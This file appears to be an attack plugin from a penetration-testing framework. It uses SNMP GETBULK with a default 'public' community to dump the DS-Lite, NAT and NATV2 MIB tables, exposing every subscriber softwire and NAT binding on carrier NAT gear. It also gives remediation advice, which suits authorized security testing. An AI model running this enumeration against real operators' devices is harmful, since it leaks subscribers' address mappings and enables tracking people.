"""Enumerate every subscriber softwire / NAT binding via the transition MIBs (recon).

A single GETBULK over the DS-Lite MIB (RFC 7870, dsliteMIBObjects 1.3.6.1.2.1.240.1), the
NAT session table (RFC 4008, 1.3.6.1.2.1.123.1.9), or the NATV2-MIB (RFC 7659,
natv2MIBObjects 1.3.6.1.2.1.234.1) pulls the operator's whole state in one request/response:
every customer's softwire endpoint and every active NAT binding (inside/outside
address+port). With a read community this is a mass privacy/attribution leak - the CGN's
entire subscriber map. Point ``--agent``/``--community`` at a real agent, or override
``--base-oid`` to walk any subtree."""
from __future__ import annotations

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.plugins.snmp import _snmp


class SNMPTransitionEnum(AttackPlugin):
    id = "snmp-transition-enum"
    name = "Transition-MIB subscriber/NAT-binding enumeration"
    category = "snmp"
    aliases = ("snmp-enum", "mib-walk")
    description = (
        "GETBULK the DS-Lite MIB (RFC 7870), NAT-MIB (RFC 4008) and/or NATV2-MIB "
        "(RFC 7659) so one read community dumps every subscriber softwire and active NAT "
        "binding - the whole CGN state map."
    )
    survey_ref = "8"
    rfc_refs = ("RFC 7870", "RFC 7659", "RFC 4008", "RFC 3416")
    efficacy = (
        "Dumps state only where a read community is accepted and the device implements the "
        "transition MIBs (RFC 7870/4008/7659); SNMPv3/ACLs or unimplemented MIBs yield nothing."
    )
    severity = "high"
    active = True
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("agent", "SNMP agent (AFTR/CGN) IPv6 address", default="2001:db8:a::1"),
            PluginOption("community", "read community", default="public"),
            PluginOption("mib", "which MIB(s) to walk", default="all",
                         choices=["dslite", "nat", "natv2", "both", "all"]),
            PluginOption("base-oid", "override: walk this subtree instead of the MIB presets",
                         default=None),
            PluginOption("max-rows", "GETBULK max-repetitions (rows per request)",
                         default=40, type=int),
            PluginOption("port", "SNMP agent UDP port", default=_snmp.SNMP_PORT, type=int),
            PluginOption("agent-mac", "explicit agent MAC (skips ND resolution)", default=None),
        ]

    def _roots(self, ctx: AttackContext) -> list[str]:
        override = ctx.opt("base-oid")
        if override:
            return [override]
        return _snmp.MIB_ROOTS.get(ctx.opt("mib", "all"), _snmp.MIB_ROOTS["all"])

    def build(self, ctx: AttackContext) -> list:
        agent = ctx.opt("agent", "2001:db8:a::1")
        community = ctx.opt("community", "public")
        mac = ctx.opt("agent-mac")
        rows = ctx.opt("max-rows", 40)
        port = int(ctx.opt("port", _snmp.SNMP_PORT))
        # One GETBULK per root subtree (each pulls up to max-rows rows in a single reply).
        return [_snmp.snmp_getbulk(ctx, agent, community, [root], rows, mac, port=port)
                for root in self._roots(ctx)]

    def sniff_filter(self, ctx: AttackContext) -> str:
        return f"udp and src port {int(ctx.opt('port', _snmp.SNMP_PORT))}"

    def analyze(self, ctx: AttackContext, packets: list) -> list[dict]:
        findings: list[dict] = []
        roots = self._roots(ctx)
        for pkt in packets:
            for oid, val in _snmp.response_varbinds(pkt):
                mib = ("dslite" if _snmp.oid_in_subtree(oid, _snmp.DSLITE_MIB)
                       else "nat" if _snmp.oid_in_subtree(oid, _snmp.NAT_MIB)
                       else "natv2" if _snmp.oid_in_subtree(oid, _snmp.NATV2_MIB)
                       else "other")
                # Only rows inside a walked subtree (GETBULK can run past the end of it),
                # matched on arc boundaries so a sibling subtree is not swept in.
                if any(_snmp.oid_in_subtree(oid, r) for r in roots):
                    findings.append({"type": "mib-object", "mib": mib,
                                     "oid": oid, "value": val})
        return findings

    def remediation(self) -> str:
        return (
            "Treat the subscriber-mapping MIBs as sensitive: restrict SNMP to a management "
            "plane, use SNMPv3 authPriv, and apply VACM views that exclude the DS-Lite/NAT "
            "binding tables from any community reachable off the management network."
        )
